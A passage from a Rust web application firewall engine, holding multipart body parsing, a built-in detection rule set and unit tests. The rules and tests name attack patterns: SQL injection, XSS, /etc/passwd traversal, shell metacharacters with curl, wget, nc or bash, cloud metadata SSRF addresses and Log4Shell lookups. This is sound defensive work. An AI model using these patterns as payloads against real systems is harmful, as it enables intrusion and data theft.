            media.as_str(),
            "application/octet-stream"
                | "application/pdf"
                | "application/zip"
                | "application/gzip"
                | "application/x-gzip"
                | "application/x-tar"
                | "application/x-7z-compressed"
                | "font/woff"
                | "font/woff2"
        )
}

fn inspect_multipart_parts(body: &[u8], boundary: &str, scan: &mut impl FnMut(&str)) {
    let delim = format!("--{boundary}");
    let delim_bytes = delim.as_bytes();
    let mut parts_seen = 0usize;
    let mut cursor = 0usize;
    while parts_seen < 64 && cursor < body.len() {
        let Some(rel_start) = body[cursor..]
            .windows(delim_bytes.len())
            .position(|w| w == delim_bytes)
        else {
            break;
        };
        let after_delim = cursor + rel_start + delim_bytes.len();
        if body[after_delim..].starts_with(b"--") {
            break;
        }
        let content_start = if body[after_delim..].starts_with(b"\r\n") {
            after_delim + 2
        } else if body[after_delim..].starts_with(b"\n") {
            after_delim + 1
        } else {
            after_delim
        };
        let Some(rel_end) = body[content_start..]
            .windows(delim_bytes.len())
            .position(|w| w == delim_bytes)
        else {
            break;
        };
        let part = &body[content_start..content_start + rel_end];
        cursor = content_start + rel_end;
        parts_seen += 1;

        let header_split = part
            .windows(4)
            .position(|w| w == b"\r\n\r\n")
            .map(|p| (p, p + 4))
            .or_else(|| {
                part.windows(2)
                    .position(|w| w == b"\n\n")
                    .map(|p| (p, p + 2))
            });
        let Some((hdr_end, body_start)) = header_split else {
            continue;
        };
        let headers_str = String::from_utf8_lossy(&part[..hdr_end]);
        let mut part_ct: Option<String> = None;
        for line in headers_str.lines() {
            let trimmed = line.trim();
            if trimmed.is_empty() {
                continue;
            }
            if let Some((k, v)) = trimmed.split_once(':') {
                let k_lc = k.trim().to_ascii_lowercase();
                let v_trim = v.trim();
                if k_lc == "content-type" {
                    part_ct = Some(v_trim.to_string());
                }
                scan(v_trim);
            }
        }
        if is_binary_part_content_type(part_ct.as_deref()) {
            continue;
        }
        let mut part_body = &part[body_start..];
        if let Some(stripped) = part_body.strip_suffix(b"\r\n") {
            part_body = stripped;
        } else if let Some(stripped) = part_body.strip_suffix(b"\n") {
            part_body = stripped;
        }
        let body_str = String::from_utf8_lossy(part_body);
        scan(body_str.as_ref());
    }
}

/// Starter rule set: literal prefilter for signatures/forbidden UAs/simple
/// payloads, regex deep analysis for SQLi/XSS/LFI/RCE, anomaly-scored.
pub fn builtin_rules() -> Vec<RuleSpec> {
    vec![
        // Scanner User-Agent rules (scoped to User-Agent to avoid path/body FPs)
        RuleSpec::literal("ua-sqlmap", "scanner", "sqlmap", 10).with_target(RuleTarget::UserAgent),
        RuleSpec::literal("ua-nikto", "scanner", "nikto", 10).with_target(RuleTarget::UserAgent),
        RuleSpec::literal("ua-nmap", "scanner", "nmap", 8).with_target(RuleTarget::UserAgent),
        RuleSpec::literal("ua-masscan", "scanner", "masscan", 10)
            .with_target(RuleTarget::UserAgent),
        RuleSpec::literal("ua-nuclei", "scanner", "nuclei", 10).with_target(RuleTarget::UserAgent),
        RuleSpec::literal("ua-gobuster", "scanner", "gobuster", 8)
            .with_target(RuleTarget::UserAgent),
        RuleSpec::literal("ua-dirbuster", "scanner", "dirbuster", 8)
            .with_target(RuleTarget::UserAgent),
        RuleSpec::literal("ua-wpscan", "scanner", "wpscan", 10).with_target(RuleTarget::UserAgent),
        RuleSpec::literal("xss-script-tag", "xss", "<script", 5),
        RuleSpec::literal("xss-javascript-uri", "xss", "javascript:", 5),
        RuleSpec::literal("xss-onerror", "xss", "onerror=", 5),
        RuleSpec::literal("lfi-dotdot-slash", "lfi", "../", 4),
        RuleSpec::literal("lfi-dotdot-backslash", "lfi", "..\\", 4),
        RuleSpec::literal("lfi-etc-passwd", "lfi", "/etc/passwd", 6),
        RuleSpec::literal("lfi-php-wrapper", "lfi", "php://", 6),
        RuleSpec::literal("rce-cmd-exe", "rce", "cmd.exe", 6),
        RuleSpec::literal("rce-powershell", "rce", "powershell", 6),
        // Regex rules (deep analysis, linear-time regex crate)
        RuleSpec::regex("sqli-union-select", "sqli", r"union\s+(?:all\s+)?select", 6),
        RuleSpec::regex(
            "sqli-tautology",
            "sqli",
            r#"(?:'|"|\))\s*(?:or|and)\s+(?:'|"|\d+|true|false)"#,
            6,
        ),
        RuleSpec::regex(
            "sqli-stacked",
            "sqli",
            r";\s*(?:drop|delete|update|insert|alter|create|truncate)\b",
            7,
        ),
        RuleSpec::regex(
            "sqli-time",
            "sqli",
            r"\b(?:sleep|benchmark|pg_sleep|waitfor\s+delay)\s*\(",
            7,
        ),
        RuleSpec::regex(
            "xss-event-handler",
            "xss",
            r"<[^>]*\bon(?:error|load|click|mouseover|focus)\s*=",
            6,
        ),
        RuleSpec::regex("xss-iframe", "xss", r"<iframe\b", 5),
        RuleSpec::regex("xss-svg-handler", "xss", r"<svg[^>]*\bon\w+\s*=", 6),
        RuleSpec::regex(
            "lfi-windows-paths",
            "lfi",
            r"(?:win\.ini|boot\.ini|/proc/self/environ)",
            6,
        ),
        RuleSpec::regex(
            "rce-shell-metachar",
            "rce",
            r"(?:;|\||&&|\$\()\s*(?:cat|ls|id|whoami|uname|curl|wget|nc|bash|sh)\b",
            7,
        ),
        RuleSpec::regex(
            "rce-eval-fn",
            "rce",
            r"\b(?:eval|system|exec|passthru|shell_exec|assert)\s*\(",
            7,
        ),
        RuleSpec::regex(
            "rce-shell-flag",
            "rce",
            r"\b(?:cmd|powershell|bash)\s+(?:/c|-c)\b",
            7,
        ),
        // SSRF rules
        RuleSpec::regex(
            "ssrf-cloud-metadata",
            "ssrf",
            r"(?:169\.254\.169\.254|metadata\.google\.internal|100\.100\.100\.200)",
            8,
        ),
        RuleSpec::regex(
            "ssrf-dangerous-scheme",
            "ssrf",
            r"\b(?:gopher|dict|ldap|ldaps)://|file:///",
            7,
        ),
        RuleSpec::regex(
            "ssrf-loopback-url",
            "ssrf",
            r"https?://(?:127\.0\.0\.1|localhost|0\.0\.0\.0|\[\::1?\])(?::\d+)?",
            5,
        )
        .with_paranoia_level(2),
        // XXE rules
        RuleSpec::regex(
            "xxe-entity-external",
            "xxe",
            r"<!entity\b[^>]*\b(?:system|public)\b",
            8,
        ),
        RuleSpec::regex(
            "xxe-doctype-entity",
            "xxe",
            r"<!doctype\b[^>]*\[[^\]]*<!entity\b",
            8,
        ),
        RuleSpec::regex("xxe-stream-wrapper", "xxe", r"\b(?:expect|jar)://", 7)
            .with_paranoia_level(2),
        // SSTI rules
        RuleSpec::regex(
            "ssti-template-rce",
            "ssti",
            r"(?:__class__|__mro__|__subclasses__|__globals__|freemarker\.template\.utility|t\(java\.lang\.runtime\)|#\{.*runtime)",
            8,
        ),
        RuleSpec::regex("ssti-jinja-expr", "ssti", r"\{\{[^}]{1,80}\}\}", 4).with_paranoia_level(3),
        // JNDI / Log4Shell rules
        RuleSpec::regex(
            "jndi-log4shell",
            "jndi",
            r"\$\{\s*(?:jndi|lower|upper|env|sys|java|date)\s*:",
            9,
        ),
        // NoSQLi rules
        RuleSpec::regex(
            "nosqli-mongo-operator",
            "nosqli",
            r#"(?:\"\$(?:ne|gt|gte|lt|lte|in|nin|or|and|where|exists|regex)\"\s*:|\[\$(?:ne|gt|gte|lt|lte|regex)\])"#,
            7,
        ),
        RuleSpec::regex("nosqli-js-where", "nosqli", r"\$(?:where|function)\b", 6)
            .with_paranoia_level(2),
        // HTTP protocol anomaly rules
        RuleSpec::regex(
            "protocol-crlf-injection",
            "protocol",
            r"(?:\r\n|\n|\r)(?:set-cookie|location|content-length|transfer-encoding)\s*:",
            7,
        )
        .with_paranoia_level(2),
        RuleSpec::regex("protocol-null-byte", "protocol", r"(?:%00|\x00)", 5)
            .with_paranoia_level(2),
    ]
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::state::RateLimitSettings;
    use pingora::http::RequestHeader;

    fn engine(threshold: u32, rules: Vec<RuleSpec>) -> WafEngine {
        WafEngine::new(threshold, rules).unwrap()
    }

    fn get_request(path: &[u8]) -> RequestHeader {
        RequestHeader::build("GET", path, None).unwrap()
    }

    fn settings(threshold: u32, rules: Vec<RuleConfig>) -> WafSettings {
        WafSettings {
            rate_limit: RateLimitSettings {
                requests_per_second: 10,
                burst_size: None,
                uri_requests_per_second: None,
                uri_burst_size: None,
                ..Default::default()
            },
            blacklist_ips: Vec::new(),
            allowlist_ips: Vec::new(),
            trusted_proxies: Vec::new(),
            ip_feeds: Vec::new(),
            threshold,
            rules,
            mode: WafMode::Block,
            max_request_body_bytes: Some(DEFAULT_MAX_REQUEST_BODY_BYTES),
            body_inspection_limit_bytes: Some(DEFAULT_BODY_INSPECTION_LIMIT_BYTES),
            security_headers: SecurityHeadersSettings::default(),
            geoip: crate::state::GeoIpSettings::default(),
            challenge: crate::state::ChallengeSettings::default(),
            rule_mode: RuleMode::Auto,
            disabled_builtin_categories: Vec::new(),
            body_inspection: BodyInspectionSettings::default(),
            request_headers: RequestHeadersSettings::default(),
            honeypot: HoneypotSettings::default(),
            response_inspection: ResponseInspectionSettings::default(),
            alerting: crate::state::AlertingSettings::default(),
            syslog: crate::state::SyslogSettings::default(),
            icap: crate::state::IcapSettings::default(),
            connection_pool: crate::state::ConnectionPoolSettings::default(),
            compression: crate::state::CompressionSettings::default(),
            ..Default::default()
        }
    }

    #[test]
    fn rule_transforms_and_paranoia_levels_apply_at_build_time() {
        let rule = RuleConfig {
            id: "crs-1".to_string(),
            category: "xss".to_string(),
            kind: ConfigRuleKind::Regex,
            target: RuleTarget::Path,
            pattern: r"^/<script>$".to_string(),
            score: 5,
            paranoia_level: Some(2),
            transforms: vec!["html_entity_decode".to_string(), "lowercase".to_string()],
            crs_id: Some(1),
            chain: Vec::new(),
        };
        let mut cfg = settings(5, vec![rule]);
        cfg.rule_mode = RuleMode::CustomOnly;
        cfg.paranoia_level = 1;
        let pl1 = WafEngine::from_settings(&cfg).unwrap();
        let encoded = get_request(b"/&lt;SCRIPT&gt;");
        let verdict = pl1.inspect(&encoded);
        assert!(!verdict.blocked);
        assert!(verdict.matched.is_empty());

        cfg.paranoia_level = 2;
        let pl2 = WafEngine::from_settings(&cfg).unwrap();
        let verdict = pl2.inspect(&encoded);
        assert!(verdict.blocked, "{verdict:?}");
        assert_eq!(verdict.matched[0].id.as_ref(), "crs-1");

        let plain = get_request(b"/%3Cscript%3E");
        assert!(pl2.inspect(&plain).blocked);
        let unrelated = get_request(b"/safe");
        assert!(!pl2.inspect(&unrelated).blocked);

        // Unknown transforms must fail closed at build time.
        let bad_rule = RuleConfig {
            id: "bad-transform".to_string(),
            category: "custom".to_string(),
            kind: ConfigRuleKind::Literal,
            target: RuleTarget::Any,
            pattern: "x".to_string(),
            score: 5,
            paranoia_level: None,
            transforms: vec!["not-a-transform".to_string()],
            crs_id: None,
            chain: Vec::new(),
        };
        let bad_cfg = settings(5, vec![bad_rule]);
        assert!(matches!(
            WafEngine::from_settings(&bad_cfg),
            Err(WafError::Invalid(_))
        ));
    }

    #[test]
    fn builtin_rules_compile() {
        assert!(WafEngine::builtin(5).is_ok());
    }

    #[test]
    fn clean_request_is_not_blocked() {
        let waf = WafEngine::builtin(5).unwrap();
        let mut req = get_request(b"/api/v1/items");
        req.insert_header("User-Agent", "Mozilla/5.0").unwrap();
        let verdict = waf.inspect(&req);
        assert_eq!(verdict.score, 0);
        assert!(verdict.matched.is_empty());
        assert!(!verdict.blocked);
    }

    #[test]
    fn literal_rule_blocks_scanner_user_agent() {
        let waf = engine(
            5,
            vec![RuleSpec::literal("ua-sqlmap", "scanner", "sqlmap", 10)],
        );
        let mut req = get_request(b"/");
        req.insert_header("User-Agent", "sqlmap/1.7.2").unwrap();
        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 10);
        assert_eq!(verdict.matched.len(), 1);
        assert_eq!(verdict.matched[0].id.as_ref(), "ua-sqlmap");
    }

    #[test]
    fn regex_rule_matches_decoded_query() {
        let waf = engine(
            5,
            vec![RuleSpec::regex(
                "sqli-union-select",
                "sqli",
                r"union\s+(?:all\s+)?select",
                6,
            )],
        );
        let req = get_request(b"/search?q=union%20select%20users");
        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 6);
    }

    #[test]
    fn double_encoded_path_is_normalized_before_matching() {
        let waf = engine(5, vec![RuleSpec::literal("lfi-dotdot", "lfi", "../", 9)]);
        let req = get_request(b"/search/%252e%252e%252fetc/passwd");
        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 9);
    }

    #[test]
    fn score_below_threshold_allows() {
        let waf = engine(5, vec![RuleSpec::literal("lfi-dotdot", "lfi", "../", 4)]);
        let req = get_request(b"/search/../x");
        let verdict = waf.inspect(&req);
        assert_eq!(verdict.score, 4);
        assert_eq!(verdict.matched.len(), 1);
        assert!(!verdict.blocked);
    }

    #[test]
    fn score_accumulates_and_dedupes_per_rule() {
        let waf = engine(
            5,
            vec![
                RuleSpec::literal("lfi-dotdot", "lfi", "../", 3),
                RuleSpec::literal("xss-script", "xss", "<script", 3),
            ],
        );
        let mut req = get_request(b"/search?a=../&b=%3Cscript");
        req.insert_header("User-Agent", "<script").unwrap();
        let verdict = waf.inspect(&req);
        assert_eq!(verdict.score, 6);
        assert_eq!(verdict.matched.len(), 2);
        assert!(verdict.blocked);
    }

    #[test]
    fn reload_swaps_rules_lock_free() {
        let waf = engine(5, Vec::new());
        let req = get_request(b"/search/../x");
        assert!(!waf.inspect(&req).blocked);

        waf.reload(5, vec![RuleSpec::literal("lfi-dotdot", "lfi", "../", 9)])
            .unwrap();
        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 9);
    }

    #[test]
    fn from_settings_maps_custom_rules_and_blocks() {
        let cfg = settings(
            5,
            vec![RuleConfig {
                id: "custom-secret".to_string(),
                category: "custom".to_string(),
                kind: ConfigRuleKind::Literal,
                target: RuleTarget::Any,
                pattern: "top-secret".to_string(),
                score: 9,
                ..Default::default()
            }],
        );
        let waf = WafEngine::from_settings(&cfg).unwrap();
        let mut req = get_request(b"/api");
        req.insert_header("X-Probe", "top-secret").unwrap();
        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 9);
        assert_eq!(verdict.matched.len(), 1);
        assert_eq!(verdict.matched[0].id.as_ref(), "custom-secret");
    }

    #[test]
    fn from_settings_uses_builtin_rules_when_none_configured() {
        let cfg = settings(5, Vec::new());
        let waf = WafEngine::from_settings(&cfg).unwrap();
        let mut req = get_request(b"/");
        req.insert_header("User-Agent", "sqlmap/1.7.2").unwrap();
        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 10);
    }

    #[test]
    fn from_settings_rejects_invalid_regex() {
        let cfg = settings(
            5,
            vec![RuleConfig {
                id: "bad-regex".to_string(),
                category: "sqli".to_string(),
                kind: ConfigRuleKind::Regex,
                target: RuleTarget::Any,
                pattern: "(".to_string(),
                score: 5,
                ..Default::default()
            }],
        );
        assert!(matches!(
            WafEngine::from_settings(&cfg),
            Err(WafError::Regex(_))
        ));
    }

    #[test]
    fn apply_settings_swaps_rules_and_threshold_live() {
        let waf = WafEngine::from_settings(&settings(5, Vec::new())).unwrap();
        let mut req = get_request(b"/api");
        req.insert_header("X-Probe", "top-secret").unwrap();
        assert!(!waf.inspect(&req).blocked);

        let mut cfg = settings(
            5,
            vec![RuleConfig {
                id: "custom-secret".to_string(),
                category: "custom".to_string(),
                kind: ConfigRuleKind::Literal,
                target: RuleTarget::Any,
                pattern: "top-secret".to_string(),
                score: 6,
                ..Default::default()
            }],
        );
        waf.apply_settings(&cfg).unwrap();
        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 6);

        cfg.threshold = 7;
        waf.apply_settings(&cfg).unwrap();
        let verdict = waf.inspect(&req);
        assert!(!verdict.blocked);
        assert_eq!(verdict.score, 6);

        cfg.threshold = 6;
        waf.apply_settings(&cfg).unwrap();
        assert!(waf.inspect(&req).blocked);

        cfg.rules.clear();
        waf.apply_settings(&cfg).unwrap();
        let mut ua_req = get_request(b"/");
        ua_req.insert_header("User-Agent", "sqlmap/1.7.2").unwrap();
        assert!(waf.inspect(&ua_req).blocked);
    }

    #[test]
    fn failed_apply_settings_preserves_previous_rules() {
        let waf = engine(5, vec![RuleSpec::literal("lfi-dotdot", "lfi", "../", 9)]);
        let req = get_request(b"/search/../x");
        assert!(waf.inspect(&req).blocked);

        let bad = settings(
            5,
            vec![RuleConfig {
                id: "bad-regex".to_string(),
                category: "sqli".to_string(),
                kind: ConfigRuleKind::Regex,
                target: RuleTarget::Any,
                pattern: "(".to_string(),
                score: 5,
                ..Default::default()
            }],
        );
        assert!(matches!(waf.apply_settings(&bad), Err(WafError::Regex(_))));

        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 9);
        assert_eq!(verdict.matched[0].id.as_ref(), "lfi-dotdot");
    }

    #[test]
    fn literal_rule_is_case_insensitive() {
        let waf = engine(
            5,
            vec![RuleSpec::literal("ua-sqlmap", "scanner", "sqlmap", 10)],
        );
        let mut req = get_request(b"/");
        req.insert_header("User-Agent", "SQLMAP/1.7.2").unwrap();
        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 10);
    }

    #[test]
    fn regex_rule_is_case_insensitive() {
        let waf = engine(
            5,
            vec![RuleSpec::regex(
                "sqli-union-select",
                "sqli",
                r"union\s+select",
                6,
            )],
        );
        let req = get_request(b"/search?q=UNION%20SELECT%20users");
        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 6);
    }

    #[test]
    fn exact_threshold_boundary_blocks_at_threshold_only() {
        let rules = || vec![RuleSpec::literal("lfi-dotdot", "lfi", "../", 5)];

        let req = get_request(b"/search/../x");
        let at_threshold = engine(5, rules()).inspect(&req);
        assert_eq!(at_threshold.score, 5);
        assert!(at_threshold.blocked);

        let below = engine(6, rules()).inspect(&req);
        assert_eq!(below.score, 5);
        assert!(!below.blocked);
    }

    #[test]
    fn regex_rule_dedupes_across_fields() {
        let waf = engine(
            5,
            vec![RuleSpec::regex(
                "sqli-union-select",
                "sqli",
                r"union\s+select",
                6,
            )],
        );
        let mut req = get_request(b"/union%20select/x?q=union%20select");
        req.insert_header("User-Agent", "union select").unwrap();
        let verdict = waf.inspect(&req);
        assert_eq!(verdict.score, 6);
        assert_eq!(verdict.matched.len(), 1);
        assert!(verdict.blocked);
    }

    #[test]
    fn failed_reload_preserves_previous_rules() {
        let waf = engine(5, vec![RuleSpec::literal("lfi-dotdot", "lfi", "../", 9)]);
        let req = get_request(b"/search/../x");
        assert!(waf.inspect(&req).blocked);

        let result = waf.reload(5, vec![RuleSpec::regex("bad-regex", "sqli", "(", 9)]);
        assert!(matches!(result, Err(WafError::Regex(_))));

        let verdict = waf.inspect(&req);
        assert!(verdict.blocked);
        assert_eq!(verdict.score, 9);
        assert_eq!(verdict.matched[0].id.as_ref(), "lfi-dotdot");
    }

    #[test]
    fn score_saturates_instead_of_overflowing() {
        let waf = engine(
            5,
            vec![
                RuleSpec::literal("lfi-dotdot", "lfi", "../", u32::MAX),
                RuleSpec::literal("search-path", "custom", "search", 5),
            ],
        );
        let req = get_request(b"/search/../x");
        let verdict = waf.inspect(&req);
        assert_eq!(verdict.score, u32::MAX);
        assert_eq!(verdict.matched.len(), 2);
        assert!(verdict.blocked);
    }

    #[test]
    fn invalid_threshold_and_empty_patterns_are_rejected() {
        assert!(matches!(
            WafEngine::new(0, Vec::new()),
            Err(WafError::Invalid(_))
        ));
        assert!(matches!(
            WafEngine::new(5, vec![RuleSpec::literal("r1", "xss", "", 5)]),
            Err(WafError::Invalid(_))
        ));
        assert!(matches!(
            WafEngine::new(5, vec![RuleSpec::regex("r2", "xss", "   ", 5)]),
            Err(WafError::Invalid(_))
        ));
        assert!(matches!(
            WafEngine::new(5, vec![RuleSpec::literal("  ", "xss", "abc", 5)]),
            Err(WafError::Invalid(_))
        ));
        assert!(WafEngine::new(5, vec![RuleSpec::literal("r3", "xss", "abc", 5)]).is_ok());
    }

    #[test]
    fn monitor_mode_flags_without_blocking_and_swaps_live() {
        let mut cfg = settings(
            5,
            vec![RuleConfig {
                id: "xss-script".to_string(),
                category: "xss".to_string(),
                kind: ConfigRuleKind::Literal,
                target: RuleTarget::Any,
                pattern: "<script".to_string(),
                score: 5,
                ..Default::default()
            }],
        );
        cfg.mode = WafMode::Monitor;
        cfg.max_request_body_bytes = Some(1024);

        let waf = WafEngine::from_settings(&cfg).unwrap();
        assert_eq!(waf.mode(), WafMode::Monitor);
        assert_eq!(waf.max_request_body_bytes(), Some(1024));

        let req = get_request(b"/search?q=%3Cscript");
        let verdict = waf.inspect(&req);
        assert_eq!(verdict.mode, WafMode::Monitor);
        assert!(verdict.would_block);
        assert!(!verdict.blocked);

        cfg.mode = WafMode::Block;
        cfg.max_request_body_bytes = None;
        waf.apply_settings(&cfg).unwrap();
        assert_eq!(waf.mode(), WafMode::Block);
        assert_eq!(waf.max_request_body_bytes(), None);

        let verdict = waf.inspect(&req);
        assert_eq!(verdict.mode, WafMode::Block);
        assert!(verdict.would_block);
        assert!(verdict.blocked);
    }

    #[test]
    fn targeted_rules_only_match_designated_fields() {
        let waf = engine(
            5,
            vec![
                RuleSpec::literal("ua-only", "scanner", "sqlmap", 10)
                    .with_target(RuleTarget::UserAgent),
                RuleSpec::literal("path-only", "path", "secret-admin", 6)
                    .with_target(RuleTarget::Path),
                RuleSpec::literal("query-only", "query", "drop_table", 6)
                    .with_target(RuleTarget::Query),
                RuleSpec::literal("referer-only", "referer", "evil.test", 6)
                    .with_target(RuleTarget::Referer),
                RuleSpec::literal("cookie-only", "cookie", "forged=1", 6)
                    .with_target(RuleTarget::Cookie),
                RuleSpec::literal("headers-only", "header", "x-bad", 6)
                    .with_target(RuleTarget::Headers),
                RuleSpec::literal("body-only", "body", "payload-bad", 6)
                    .with_target(RuleTarget::Body),
            ],
        );

        let mut clean = get_request(b"/docs/sqlmap?q=secret-admin&r=evil.test&c=forged=1");
        clean.insert_header("User-Agent", "Mozilla/5.0").unwrap();
        clean
            .insert_header("Referer", "https://example.test/payload-bad")
            .unwrap();
        assert!(!waf.inspect(&clean).blocked);

        let mut ua = get_request(b"/");
        ua.insert_header("User-Agent", "sqlmap/1.7").unwrap();
        assert_eq!(waf.inspect(&ua).matched[0].id.as_ref(), "ua-only");

        assert_eq!(
            waf.inspect(&get_request(b"/secret-admin")).matched[0]
                .id
                .as_ref(),
            "path-only"
        );
        assert_eq!(
            waf.inspect(&get_request(b"/?x=drop_table")).matched[0]
                .id
                .as_ref(),
            "query-only"
        );

        let mut referer = get_request(b"/");
        referer
            .insert_header("Referer", "https://evil.test/")
            .unwrap();
        assert_eq!(waf.inspect(&referer).matched[0].id.as_ref(), "referer-only");

        let mut cookie = get_request(b"/");
        cookie.insert_header("Cookie", "a=1; forged=1").unwrap();
        assert_eq!(waf.inspect(&cookie).matched[0].id.as_ref(), "cookie-only");

        let mut header = get_request(b"/");
        header.insert_header("X-Custom", "x-bad").unwrap();
        assert_eq!(waf.inspect(&header).matched[0].id.as_ref(), "headers-only");

        let body_verdict = waf.inspect_body(b"payload-bad", false, 0, &[]);
        assert!(body_verdict.blocked);
        assert_eq!(body_verdict.matched[0].id.as_ref(), "body-only");
    }

    #[test]
    fn builtin_scanner_ua_does_not_false_positive_on_path() {
        let waf = WafEngine::builtin(5).unwrap();
        let mut req = get_request(b"/docs/sqlmap");
        req.insert_header("User-Agent", "Mozilla/5.0").unwrap();
        assert!(!waf.inspect(&req).blocked);

        let mut scanner = get_request(b"/");
        scanner.insert_header("User-Agent", "sqlmap/1.7").unwrap();
        assert!(waf.inspect(&scanner).blocked);
    }

    #[test]
    fn inspect_body_decodes_dedupes_and_respects_monitor_mode() {
        let mut cfg = settings(
            6,
            vec![
                RuleConfig {
                    id: "sqli-or".to_string(),
                    category: "sqli".to_string(),
                    kind: ConfigRuleKind::Regex,
                    target: RuleTarget::Body,
                    pattern: r"union\s+select".to_string(),
                    score: 4,
                    ..Default::default()
                },
                RuleConfig {
                    id: "hdr-flag".to_string(),
                    category: "custom".to_string(),
                    kind: ConfigRuleKind::Literal,
                    target: RuleTarget::Any,
                    pattern: "flagged".to_string(),
                    score: 3,
                    ..Default::default()
                },
            ],
        );
        cfg.rule_mode = RuleMode::CustomOnly;
        let waf = WafEngine::from_settings(&cfg).unwrap();

        let mut req = get_request(b"/api");
        req.insert_header("X-Test", "flagged").unwrap();
        let hdr_verdict = waf.inspect(&req);
        assert_eq!(hdr_verdict.score, 3);
        assert!(!hdr_verdict.blocked);

        let combined = waf.inspect_body(
            b"q=union+select+1&x=flagged",
            true,
            hdr_verdict.score,
            &hdr_verdict.matched,
        );
        assert_eq!(combined.score, 7);
        assert_eq!(combined.matched.len(), 2);
        assert!(combined.blocked);

        cfg.mode = WafMode::Monitor;
        waf.apply_settings(&cfg).unwrap();
        let monitored = waf.inspect_body(
            br#"{"q":"union select 1"}"#,
            false,
            hdr_verdict.score,
            &hdr_verdict.matched,
        );
        assert_eq!(monitored.score, 7);
        assert!(monitored.would_block);
        assert!(!monitored.blocked);
    }

    #[test]
    fn is_inspectable_content_type_filters_binary_and_multipart() {
        assert_eq!(is_inspectable_content_type(None), (true, false));
        assert_eq!(
            is_inspectable_content_type(Some("application/json; charset=utf-8")),
            (true, false)
        );
        assert_eq!(
            is_inspectable_content_type(Some("application/problem+json")),
            (true, false)
        );
        assert_eq!(
            is_inspectable_content_type(Some("application/x-www-form-urlencoded")),
            (true, true)
        );
        assert_eq!(
            is_inspectable_content_type(Some("text/plain")),
            (true, false)
        );
        assert_eq!(
            is_inspectable_content_type(Some("application/xml")),
            (true, false)
        );
        assert_eq!(
            is_inspectable_content_type(Some("application/octet-stream")),
            (false, false)
        );
        assert_eq!(
            is_inspectable_content_type(Some("multipart/form-data; boundary=abc")),
            (false, false)
        );
        assert_eq!(
            is_inspectable_content_type(Some("image/png")),
            (false, false)
        );
    }

    #[test]
    fn auto_mode_keeps_builtins_with_custom_rules_and_allows_category_disable() {
        let mut cfg = settings(
            5,
            vec![RuleConfig {
                id: "custom-secret".to_string(),
                category: "custom".to_string(),
                kind: ConfigRuleKind::Literal,
                target: RuleTarget::Any,
                pattern: "top-secret".to_string(),
                score: 9,
                ..Default::default()
            }],
        );
        let waf = WafEngine::from_settings(&cfg).unwrap();

        let mut custom_req = get_request(b"/");
        custom_req.insert_header("X-Probe", "top-secret").unwrap();
        assert!(waf.inspect(&custom_req).blocked);

        let mut scanner_req = get_request(b"/");
        scanner_req
            .insert_header("User-Agent", "sqlmap/1.7")
            .unwrap();
        assert!(waf.inspect(&scanner_req).blocked);

        // Disable scanner category only; XSS builtin and custom rule stay active.
        cfg.disabled_builtin_categories = vec!["scanner".to_string()];
        waf.apply_settings(&cfg).unwrap();
        assert!(!waf.inspect(&scanner_req).blocked);
        assert!(waf.inspect(&custom_req).blocked);
        assert!(waf.inspect(&get_request(b"/?q=%3Cscript")).blocked);

        // CustomOnly ignores builtins completely.
        cfg.rule_mode = RuleMode::CustomOnly;
        cfg.disabled_builtin_categories.clear();
        waf.apply_settings(&cfg).unwrap();
        assert!(waf.inspect(&custom_req).blocked);
        assert!(!waf.inspect(&scanner_req).blocked);
        assert!(!waf.inspect(&get_request(b"/?q=%3Cscript")).blocked);
    }

    #[test]
    fn should_inspect_body_honors_auto_custom_off_and_excluded_paths() {
        let mut cfg = settings(5, Vec::new());
        cfg.body_inspection = BodyInspectionSettings {
            mode: BodyInspectionMode::Auto,
            content_types: Vec::new(),
            excluded_paths: vec!["/upload".to_string()],
            inspect_multipart: false,
        };
        let waf = WafEngine::from_settings(&cfg).unwrap();
        assert_eq!(
            waf.should_inspect_body("/api/login", Some("application/json")),
            (true, false)
        );
        assert_eq!(
            waf.should_inspect_body("/upload/file", Some("application/json")),
            (false, false)
        );

        cfg.body_inspection = BodyInspectionSettings {
            mode: BodyInspectionMode::Custom,
            content_types: vec![
                "application/json".to_string(),
                "text/".to_string(),
                "application/x-www-form-urlencoded".to_string(),
            ],
            excluded_paths: Vec::new(),
            inspect_multipart: false,
        };
        waf.apply_settings(&cfg).unwrap();
        assert_eq!(
            waf.should_inspect_body("/a", Some("application/json; charset=utf-8")),
            (true, false)
        );
        assert_eq!(
            waf.should_inspect_body("/a", Some("text/csv")),
            (true, false)
        );
        assert_eq!(
            waf.should_inspect_body("/a", Some("application/x-www-form-urlencoded")),
            (true, true)
        );
        assert_eq!(
            waf.should_inspect_body("/a", Some("application/xml")),
            (false, false)
        );

        cfg.body_inspection.mode = BodyInspectionMode::Off;
        waf.apply_settings(&cfg).unwrap();
        assert_eq!(
            waf.should_inspect_body("/a", Some("application/json")),
            (false, false)
        );
    }

    #[test]
    fn effective_host_settings_merges_overrides_without_clobbering_global() {
        let mut global = settings(
            5,
            vec![RuleConfig {
                id: "global-rule".to_string(),
                category: "custom".to_string(),
                kind: ConfigRuleKind::Literal,
                target: RuleTarget::Any,
                pattern: "g-bad".to_string(),
                score: 5,
                ..Default::default()
            }],
        );
        let policy = HostWafPolicy {
            mode: Some(WafMode::Monitor),
            threshold: Some(9),
            paranoia_level: None,
            rule_mode: Some(RuleMode::Auto),
            disabled_builtin_categories: Some(vec!["xss".to_string()]),
            custom_rules: vec![RuleConfig {
                id: "host-rule".to_string(),
                category: "custom".to_string(),
                kind: ConfigRuleKind::Literal,
                target: RuleTarget::Any,
                pattern: "h-bad".to_string(),
                score: 9,
                ..Default::default()
            }],
            body_inspection_limit_bytes: Some(1024),
            body_inspection: Some(BodyInspectionSettings {
                mode: BodyInspectionMode::Off,
                content_types: Vec::new(),
